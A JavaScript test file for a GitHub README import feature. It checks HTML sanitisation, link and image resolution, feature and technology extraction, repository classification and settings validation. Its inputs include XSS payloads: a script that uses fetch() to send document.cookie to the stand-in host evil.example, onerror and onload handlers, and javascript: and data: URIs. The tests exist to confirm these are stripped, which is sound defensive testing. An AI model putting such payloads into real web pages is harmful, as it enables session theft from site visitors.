import { test } from 'node:test'
import assert from 'node:assert/strict'
import { load } from '../setup.mjs'

/* Deterministic extraction (server/github-sync/extract.ts) and the settings' own rules (config.ts). */

const x = await load('src/server/github-sync/extract.ts')
const cfg = await load('src/server/github-sync/config.ts')
const ctx = { fullName: 'Ale-Newport/demo', branch: 'main', path: 'README.md' }

test('HTML never survives: scripts, styles, frames and handlers go with their content; markup becomes Markdown or text', () => {
  const md = x.sanitiseReadme(`# Demo
<script>fetch('https://evil.example/?c='+document.cookie)</script>
<style>body{display:none}</style>
<iframe src="https://evil.example"></iframe>
<img src="x.png" onerror="alert(1)">
<a href="javascript:alert(1)">click</a>
<p>Hello <b>world</b> &amp; <i>friends</i></p>
<svg onload="alert(1)"><circle /></svg>
<object data="evil.swf"></object>`, ctx)
  assert.ok(!/<[a-z/!]/i.test(md.replace(/`[^`]*`/g, '')), md)
  assert.ok(!/javascript:|onerror|onload|evil\.example|document\.cookie|display:none/i.test(md), md)
  assert.ok(md.includes('Hello **world** & *friends*'), md)
  assert.ok(md.includes('![](https://raw.githubusercontent.com/Ale-Newport/demo/main/x.png)'), md)
  assert.ok(md.includes('click'), 'the words of a refused link stay')
})

test('links and pictures: only http(s) and mailto links, only https pictures, relative ones resolved on GitHub', () => {
  assert.equal(x.resolveUrl('docs/a.md', ctx, 'link'), 'https://github.com/Ale-Newport/demo/blob/main/docs/a.md')
  assert.equal(x.resolveUrl('./img/a.png', { ...ctx, path: 'docs/README.md' }, 'image'), 'https://raw.githubusercontent.com/Ale-Newport/demo/main/docs/img/a.png')
  assert.equal(x.resolveUrl('http://example.com/a.png', ctx, 'image'), 'https://example.com/a.png')
  assert.equal(x.resolveUrl('javascript:alert(1)', ctx, 'link'), null)
  assert.equal(x.resolveUrl('JaVaScRiPt:alert(1)', ctx, 'link'), null)
  assert.equal(x.resolveUrl('data:text/html;base64,PHNjcmlwdD4=', ctx, 'link'), null)
  assert.equal(x.resolveUrl('data:image/png;base64,AAAA', ctx, 'image'), null)
  assert.equal(x.resolveUrl('mailto:a@b.c', ctx, 'link'), 'mailto:a@b.c')
  assert.equal(x.isBadge('https://img.shields.io/badge/x-y-green'), true)
  assert.equal(x.isBadge('https://github.com/o/r/actions/workflows/ci.yml/badge.svg'), true)
  assert.equal(x.isBadge('https://raw.githubusercontent.com/o/r/main/shot.png'), false)
})

test('fences are kept as code (their contents are never markup), diagrams dropped, a long README is cut at a block', () => {
  const md = x.sanitiseReadme('## Use\n\n```html\n<script>alert(1)</script>\n```\n\n```mermaid\ngraph TD; A-->B\n```\n\nEnd.', ctx)
  assert.ok(md.includes('```html\n<script>alert(1)</script>\n```'), 'inside a fence it is shown as code by the renderer')
  assert.ok(!md.includes('graph TD'))
  const long = x.sanitiseReadme(Array.from({ length: 4000 }, (_, i) => `Paragraph ${i} with some words to fill the line.`).join('\n\n'), ctx)
  assert.ok(long.length <= x.MAX_README + 100)
  assert.match(long, /continues on GitHub/)
})

test('features are README lines verbatim; nothing is made up when there is no such section', () => {
  const md = x.sanitiseReadme('# T\n\nIntro text that is long enough to be a paragraph of its own.\n\n## Key features\n\n- One thing\n- Another **thing**\n\n## Install\n\n- npm i', ctx)
  assert.deepEqual(x.features(md), ['One thing', 'Another thing'])
  assert.deepEqual(x.features(x.sanitiseReadme('# T\n\nJust words here, quite a few of them really.', ctx)), [])
  assert.equal(x.firstParagraph(md), 'Intro text that is long enough to be a paragraph of its own.')
})

test('technologies come only from evidence: languages, topics, manifests, the README’s stack section', () => {
  const t = x.technologies({ languages: [{ name: 'TypeScript', share: 0.9 }, { name: 'Shell', share: 0.05 }, { name: 'CSS', share: 0.01 }], topics: ['nextjs'], dependencies: ['three', 'left-pad'], stack: 'Deployed on Cloudflare Workers.' })
  assert.deepEqual(t, ['TypeScript', 'Cloudflare Workers', 'Next.js', 'Three.js'])
  assert.deepEqual(x.technologies({ languages: [], topics: [], dependencies: [], stack: '' }), [])
  assert.deepEqual(x.manifestDependencies('requirements.txt', 'fastapi==0.1\n# comment\nnumpy>=1\n-r other.txt'), ['fastapi', 'numpy'])
  assert.deepEqual(x.manifestDependencies('package.json', '{"dependencies":{"react":"1"},"devDependencies":{"vite":"1"}}'), ['react', 'vite'])
  assert.deepEqual(x.manifestDependencies('package.json', 'not json'), [])
})

test('the group follows the rule table; the language decides only without evidence', () => {
  assert.equal(x.classify({ name: 'x', topics: ['machine-learning'], technologies: [], description: null, intro: null, language: 'Python' }).group, 'ai-ml')
  assert.equal(x.classify({ name: 'x', topics: ['react-native', 'ios'], technologies: [], description: 'Chat over Bluetooth on phones', intro: null, language: 'TypeScript' }).group, 'mobile')
  assert.equal(x.classify({ name: 'Labyrinth', topics: [], technologies: [], description: 'A maze solver', intro: null, language: 'JavaScript' }).group, 'games')
  assert.equal(x.classify({ name: 'x', topics: [], technologies: [], description: null, intro: null, language: 'Rust' }).group, 'systems')
  assert.equal(x.classify({ name: 'x', topics: [], technologies: [], description: null, intro: null, language: null }).group, 'other')
})

test('titles and addresses', () => {
  assert.equal(x.titleOf('swapIT', 'Toolbox'), 'Toolbox')
  assert.equal(x.titleOf('law_animations', null), 'Law Animations')
  assert.equal(x.titleOf('silicon', 'SILICON'), 'Silicon')
  assert.equal(x.titleOf('demo', 'README'), 'Demo')
  assert.equal(x.slugify('Conway_GameOfLife'), 'conway-gameoflife')
  assert.equal(x.slugify('Café Été'), 'cafe-ete')
  assert.equal(x.slugify('***'), 'project')
})

test('settings: name patterns, tolerant reading, strict writing', () => {
  assert.equal(cfg.matchesName('homebrew-*', 'Homebrew-Tap'), true)
  assert.equal(cfg.matchesName('*.github.io', 'ale.github.io'), true)
  assert.equal(cfg.matchesName('*-support', 'support'), false)
  assert.equal(cfg.matchesName('a.b', 'aXb'), false, 'a dot is a dot')
  const d = cfg.defaultConfig()
  assert.equal(d.frequencyHours, 24)
  assert.equal(d.auto, true)
  const tolerant = cfg.readConfig({ version: 1, auto: false, frequencyHours: 9999, rules: { excludeForks: false }, repos: { 12: { mode: 'exclude' }, bad: { mode: 'x' } }, order: [3, 'x'] })
  assert.equal(tolerant.auto, false)
  assert.equal(tolerant.frequencyHours, 24)
  assert.equal(tolerant.rules.excludeForks, false)
  assert.equal(tolerant.rules.excludeArchived, true)
  assert.deepEqual(Object.keys(tolerant.repos), ['12'])
  assert.deepEqual(tolerant.order, [3])
  assert.throws(() => cfg.parseConfig({ ...d, frequencyHours: 0 }))
  assert.throws(() => cfg.parseConfig({ ...d, repos: { 1: { mode: 'auto', overrides: { image: 'javascript:alert(1)' } } } }))
  assert.throws(() => cfg.parseConfig({ ...d, repos: { 1: { mode: 'auto', overrides: { liveUrl: 'ftp://x' } } } }))
  assert.throws(() => cfg.parseConfig({ ...d, rules: { ...d.rules, excludeNames: ['<script>'] } }))
  assert.equal(cfg.parseConfig({ ...d, repos: { 1: { mode: 'auto', overrides: { image: '/blog-media/abcdefghij0123456789/a.png' } } } }).repos['1'].featured, false)
})
